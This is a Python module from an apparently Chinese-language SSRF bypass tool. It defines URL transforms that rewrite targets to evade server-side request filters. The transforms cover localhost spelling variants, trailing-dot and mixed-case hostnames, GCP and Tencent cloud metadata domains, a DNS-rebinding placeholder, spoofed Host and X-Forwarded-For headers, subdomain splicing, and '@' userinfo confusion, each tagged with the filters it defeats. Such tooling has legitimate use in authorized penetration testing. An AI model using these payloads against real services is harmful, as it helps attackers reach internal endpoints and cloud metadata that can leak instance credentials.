"""Category F: hostname, DNS and header-oriented transforms."""

from __future__ import annotations

from ..url_utils import parse_url, replace_host
from .base import Transform


class LocalhostVariant(Transform):
    id = "localhost_variant"
    name = "localhost 主机名"
    category = "host_dns"
    description = "把主机替换为 localhost，用于绕过只检查 IP 字面量的规则。"
    applicable_when = ["private_ip_blocked", "redirect_not_followed", "dns_rebind_blocked"]
    risk_note = "localhost 依赖系统 hosts 与解析配置；如果规则同时封禁 localhost 字符串，应改用尾点或大小写变体。"
    example = "http://localhost/"

    def apply(self, target: str) -> str:
        return replace_host(target, "localhost")


class LocalhostTrailingDot(Transform):
    id = "localhost_trailing_dot"
    name = "localhost 尾点"
    category = "host_dns"
    description = "把主机写为 localhost.（FQDN 尾点形式）。"
    applicable_when = ["localhost_blocked", "keyword_filter", "case_sensitive"]
    risk_note = "尾点是合法 FQDN 表示；是否解析到回环以及过滤器是否去掉尾点取决于实现。"
    blocked_by = ["dot_filtered"]
    example = "http://localhost./"

    def apply(self, target: str) -> str:
        return replace_host(target, "localhost.")


class LocalhostUppercase(Transform):
    id = "localhost_uppercase"
    name = "LOCALHOST 大写"
    category = "host_dns"
    description = "把主机写为全大写 LOCALHOST。"
    applicable_when = ["localhost_blocked", "keyword_filter", "case_sensitive"]
    risk_note = "DNS 主机名大小写不敏感；大小写敏感的字符串黑名单可能漏判。"
    example = "http://LOCALHOST/"

    def apply(self, target: str) -> str:
        return replace_host(target, "LOCALHOST")


class TrailingDotHost(Transform):
    id = "trailing_dot_host"
    name = "主机尾点域名"
    category = "host_dns"
    description = "在现有主机名末尾追加一个点，例如 127.0.0.1 变为 127.0.0.1.。"
    applicable_when = ["domain_whitelist", "metadata_blocked", "keyword_filter"]
    risk_note = "尾点形式在 DNS 中表示绝对域名；纯 IP 尾部加点未必被所有解析器接受。IPv6 主机不加尾点。"
    blocked_by = ["dot_filtered", "colon_filtered"]
    example = "http://127.0.0.1./"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.host or ":" in parsed.host or parsed.host.endswith("."):
            return target
        return replace_host(target, f"{parsed.host}.")


class GoogleMetadataDomain(Transform):
    id = "google_metadata_domain"
    name = "GCP 元数据域名"
    category = "host_dns"
    description = "把主机替换为 metadata.google.internal，保留端口与路径。"
    applicable_when = ["metadata_blocked", "private_ip_blocked", "domain_whitelist"]
    risk_note = "GCP 元数据请求通常还需要 Metadata-Flavor: Google 请求头；此变换只改主机，不添加请求头。"
    blocked_by = ["dot_filtered", "colon_filtered"]
    example = "http://metadata.google.internal/computeMetadata/v1/"

    def apply(self, target: str) -> str:
        return replace_host(target, "metadata.google.internal")


class TencentMetadataDomain(Transform):
    id = "tencent_metadata_domain"
    name = "腾讯云元数据域名"
    category = "host_dns"
    description = "把主机替换为 metadata.tencentyun.com，保留端口与路径。"
    applicable_when = ["metadata_blocked", "private_ip_blocked", "domain_whitelist"]
    risk_note = "仅腾讯云环境可用；元数据服务可能有额外的请求头或实例角色要求。"
    blocked_by = ["dot_filtered", "colon_filtered"]
    example = "http://metadata.tencentyun.com/latest/meta-data/"

    def apply(self, target: str) -> str:
        return replace_host(target, "metadata.tencentyun.com")


class DNSRebindingPlaceholder(Transform):
    id = "dns_rebinding_placeholder"
    name = "DNS Rebinding 域名占位"
    category = "host_dns"
    description = "生成 http://{rebind-domain}<path> 的占位 URL，表示使用低 TTL、可切换解析结果的攻击者域名。"
    applicable_when = ["dns_rebind_possible", "domain_whitelist", "metadata_blocked"]
    hint_only = True
    risk_note = "占位符不是真实域名，本工具不做 DNS 查询。需要自行控制域名与解析记录，并确认授权范围。"
    blocked_by = ["dns_rebind_blocked", "dot_filtered"]
    example = "http://{rebind-domain}/"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        path = parsed.path if parsed.has_authority and parsed.path.startswith("/") else "/"
        if parsed.has_authority and parsed.host and not parsed.path:
            path = "/"
        return f"http://{{rebind-domain}}{path}"


class HostHeaderHint(Transform):
    id = "host_header_hint"
    name = "Host 头提示"
    category = "host_dns"
    description = "生成 Host: <当前主机[:端口]> 的文本提示，供手工设置请求头时参考。"
    applicable_when = ["host_header_trusted", "header_not_checked"]
    output_protocols = ["preserve"]
    hint_only = True
    risk_note = "这是请求头文本而非 URL；只有当上游按 Host 头路由、且过滤器与服务端使用不同 Host 语义时才可能形成绕过。"
    blocked_by = ["json_body_only", "form_body_only"]
    example = "Host: 127.0.0.1"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.host:
            return target
        return f"Host: {parsed.hostport}"


class XForwardedForHint(Transform):
    id = "x_forwarded_for_hint"
    name = "X-Forwarded-For 提示"
    category = "host_dns"
    description = "生成 X-Forwarded-For: 127.0.0.1 的文本提示。"
    applicable_when = ["host_header_trusted", "header_not_checked"]
    output_protocols = ["preserve"]
    hint_only = True
    risk_note = "只有在应用信任反向代理头、且过滤器不检查该头时才有意义；本工具不添加真实请求头。"
    blocked_by = ["json_body_only", "form_body_only"]
    example = "X-Forwarded-For: 127.0.0.1"

    def apply(self, target: str) -> str:
        clue = "X-Forwarded-For: 127.0.0.1"
        if target.lstrip().startswith(("Host:", "X-Forwarded-For:", "Location:")):
            if clue in target:
                return target
            return f"{target.rstrip()}\n{clue}"
        return clue


class DomainCaseVariant(Transform):
    id = "domain_case_variant"
    name = "域名大小写混合"
    category = "host_dns"
    description = "把主机名中的字母按交替大小写重写，例如 example.com 变为 ExAmPlE.CoM。"
    applicable_when = ["case_sensitive", "domain_whitelist"]
    risk_note = "DNS 主机名大小写不敏感；仅大小写敏感的白名单/黑名单匹配会产生差异。"
    blocked_by = ["dot_filtered"]
    example = "http://ExAmPlE.CoM/"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.host:
            return target
        if not any(char.isalpha() for char in parsed.host):
            return target
        alternated = "".join(
            char.upper() if index % 2 == 0 else char.lower() for index, char in enumerate(parsed.host)
        )
        return replace_host(target, alternated)


class SubdomainSplice(Transform):
    id = "subdomain_splice"
    name = "子域名拼接"
    category = "host_dns"
    description = "在现有主机后追加 .example.com，例如 127.0.0.1 变为 127.0.0.1.example.com。"
    applicable_when = ["domain_whitelist", "keyword_filter"]
    risk_note = "需要能控制 example.com 下的通配解析且授权范围内可解析；本工具不做 DNS 解析。若规则只检查后缀，可能被误判为白名单域名。"
    blocked_by = ["dot_filtered", "colon_filtered"]
    example = "http://127.0.0.1.example.com/"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.host or ":" in parsed.host:
            return target
        base = parsed.host.rstrip(".")
        return replace_host(target, f"{base}.example.com")


class UserinfoHostAppend(Transform):
    id = "userinfo_host_append"
    name = "用户信息拼接"
    category = "host_dns"
    description = "在 authority 前拼接 example.com@，让原主机位于 userinfo 之后。"
    applicable_when = ["domain_whitelist", "private_ip_blocked", "metadata_blocked"]
    risk_note = "与反向 @ 混淆类似：只有按最后一个 @ 之后部分取主机的解析器才会连接原主机。"
    blocked_by = ["dot_filtered", "at_filtered"]
    example = "http://example.com@127.0.0.1/"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.authority:
            return target
        return parsed.render(authority=f"example.com@{parsed.authority}")


TRANSFORMS = [
    LocalhostVariant,
    LocalhostTrailingDot,
    LocalhostUppercase,
    TrailingDotHost,
    GoogleMetadataDomain,
    TencentMetadataDomain,
    DNSRebindingPlaceholder,
    HostHeaderHint,
    XForwardedForHint,
    DomainCaseVariant,
    SubdomainSplice,
    UserinfoHostAppend,
]
